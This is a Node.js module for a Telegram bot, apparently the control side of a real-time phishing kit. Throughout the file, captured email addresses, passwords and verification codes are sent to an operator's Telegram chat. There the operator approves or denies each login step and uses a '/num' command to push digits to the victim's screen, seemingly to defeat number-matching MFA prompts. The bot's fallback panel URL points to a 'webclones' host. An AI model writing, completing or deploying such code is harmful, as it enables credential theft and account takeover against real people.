'use strict';

const crypto = require('node:crypto');
const pending = require('./pending');

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT = process.env.TELEGRAM_CHAT_ID;
const SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';
const PUBLIC = process.env.PUBLIC_URL || process.env.RENDER_EXTERNAL_URL || '';
const API = TOKEN ? `https://api.telegram.org/bot${TOKEN}` : null;

let offset = 0;
let running = false;

const enabled = () => Boolean(API);

const esc = (s) =>
  String(s ?? '').replace(/[&<>]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));

async function call(method, body) {
  try {
    const res = await fetch(`${API}/${method}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    });
    const json = await res.json();
    if (!json.ok && json.description) {
      console.error(`[telegram] ${method}: ${json.description}`);
    }
    return json;
  } catch (err) {
    console.error(`[telegram] ${method} failed:`, err.message);
    return { ok: false };
  }
}

function label(rec) {
  if (rec.step === 'email') return 'Email';
  if (rec.step === 'password') return 'Password';
  if (rec.step === 'code') return 'Verification code';
  return rec.step;
}

function body(rec) {
  const p = rec.payload;
  if (rec.step === 'email') return p.email;
  if (rec.step === 'password') return p.password;
  if (rec.step === 'code') return p.code || '(resend)';
  return JSON.stringify(p);
}

async function notify(rec) {
  if (!enabled() || !CHAT) {
    console.log('[telegram] no TELEGRAM_CHAT_ID — request not delivered');
    return;
  }
  await call('sendMessage', {
    chat_id: CHAT,
    parse_mode: 'HTML',
    text:
      `<b>${esc(label(rec))}</b>\n<code>${esc(body(rec))}</code>\n\n` +
      `Approve or deny below.`,
    reply_markup: {
      inline_keyboard: [
        [
          { text: 'Approve', callback_data: `ok:${rec.id}` },
          { text: 'Deny', callback_data: `no:${rec.id}` },
        ],
      ],
    },
  });
}

const menu = () => ({
  inline_keyboard: [
    [
      { text: 'Waiting requests', callback_data: 'menu:pending' },
      { text: 'Set number', callback_data: 'menu:num' },
    ],
    [
      { text: 'Open panel', url: `${PUBLIC || 'https://webclones.onrender.com'}/admin` },
      { text: 'Status', callback_data: 'menu:status' },
    ],
  ],
});

async function showMenu(chatId) {
  const open = pending.listOpen();
  await call('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text:
      `<b>Sign-in relay</b>\n` +
      `Queue: ${open.length}\n` +
      `Chat id: <code>${chatId}</code>\n\n` +
      `Pick something below, or send <code>/num 42</code> to push a number to the screen.`,
    reply_markup: menu(),
  });
}

async function handleUpdate(u) {
  if (u.callback_query) {
    const data = String(u.callback_query.data || '');
    const chatId = u.callback_query.message.chat.id;
    await call('answerCallbackQuery', { callback_query_id: u.callback_query.id });

    if (data.startsWith('ok:') || data.startsWith('no:')) {
      const [verb, id] = data.split(':');
      const status = verb === 'ok' ? 'approved' : 'denied';
      const rec = pending.decide(id, status);
      if (rec) {
        await call('editMessageText', {
          chat_id: chatId,
          message_id: u.callback_query.message.message_id,
          parse_mode: 'HTML',
          text: `${status === 'approved' ? '✅' : '❌'} <b>${esc(label(rec))}</b>\n<code>${esc(
            body(rec)
          )}</code>`,
        });
      }
      return;
    }

    if (data === 'menu:pending') {
      const open = pending.listOpen();
      if (!open.length) {
        return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
      }
      for (const r of open) {
        await call('sendMessage', {
          chat_id: chatId,
          parse_mode: 'HTML',
          text: `<b>${esc(label(r))}</b>\n<code>${esc(body(r))}</code>`,
          reply_markup: {
            inline_keyboard: [
              [
                { text: 'Approve', callback_data: `ok:${r.id}` },
                { text: 'Deny', callback_data: `no:${r.id}` },
              ],
            ],
          },
        });
      }
      return;
    }

    if (data === 'menu:num') {
      return call('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text: 'Send <code>/num 42</code> with the digits you want on the screen.',
      });
    }

    if (data === 'menu:status') {
      const open = pending.listOpen();
      return call('sendMessage', {
        chat_id: chatId,
        parse_mode: 'HTML',
        text:
          `Queue: ${open.length}\n` +
          `Chat: <code>${CHAT || 'unset'}</code>\n` +
          `Mode: ${PUBLIC && SECRET ? 'webhook' : 'polling'}`,
      });
    }
    return;
  }

  const msg = u.message;
  const text = (msg?.text || '').trim();
  const chatId = msg?.chat?.id;
  if (!chatId) return;

  if (text === '/start' || text === '/menu' || text === '/help') {
    return showMenu(chatId);
  }

  if (text === '/id') {
    return call('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text: `Your chat id is <code>${chatId}</code>`,
    });
  }

  if (text.startsWith('/num')) {
    const value = text.split(/\s+/)[1];
    if (!value) return call('sendMessage', { chat_id: chatId, text: 'Usage: /num 42' });
    const target = pending.newestOpen('code') || pending.newestOpen();
    if (!target) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
    pending.setNumber(target.id, value);
    return call('sendMessage', { chat_id: chatId, text: `Number ${value} sent to the screen.` });
  }

  if (text === '/pending') {
    const open = pending.listOpen();
    if (!open.length) return call('sendMessage', { chat_id: chatId, text: 'Nothing is waiting.' });
    return call('sendMessage', {
      chat_id: chatId,
      text: open.map((r) => `${r.step}: ${body(r)}`).join('\n'),
    });
  }
}

/* ---------- webhook mode ---------- */
function secret() {
  return SECRET;
}

async function setWebhook() {
  if (!enabled() || !PUBLIC || !SECRET) return false;
  const url = `${PUBLIC.replace(/\/$/, '')}/tg/${SECRET}`;
  const res = await call('setWebhook', {
    url,
    secret_token: SECRET,
    allowed_updates: ['message', 'callback_query'],
    drop_pending_updates: true,
  });
  if (res.ok) console.log(`[telegram] webhook set to ${url}`);
  return Boolean(res.ok);
}

/* ---------- polling mode (fallback) ---------- */
async function loop() {
  if (!enabled() || running) return;
  running = true;
  while (running) {
    const res = await call('getUpdates', {
      offset,
      timeout: 25,
      allowed_updates: ['message', 'callback_query'],
    });
    if (!res.ok) {
      await new Promise((r) => setTimeout(r, res.description?.includes('Conflict') ? 5000 : 3000));
      continue;
    }
    for (const u of res.result || []) {
      offset = u.update_id + 1;
      await handleUpdate(u);
    }
  }
}

async function start() {
  if (!enabled()) {
    console.log('[telegram] disabled — set TELEGRAM_BOT_TOKEN');
    return;
  }

  await call('setMyCommands', {
    commands: [
      { command: 'start', description: 'Menu' },
      { command: 'pending', description: 'List waiting requests' },
      { command: 'num', description: 'Set the push number' },
      { command: 'id', description: 'Show this chat id' },
    ],
  });

  if (await setWebhook()) return;

  console.log('[telegram] polling (no PUBLIC_URL or TELEGRAM_WEBHOOK_SECRET)');
  await call('deleteWebhook', { drop_pending_updates: true });
  loop();
}

function stop() {
  running = false;
}

module.exports = { start, stop, notify, enabled, handleUpdate, secret };
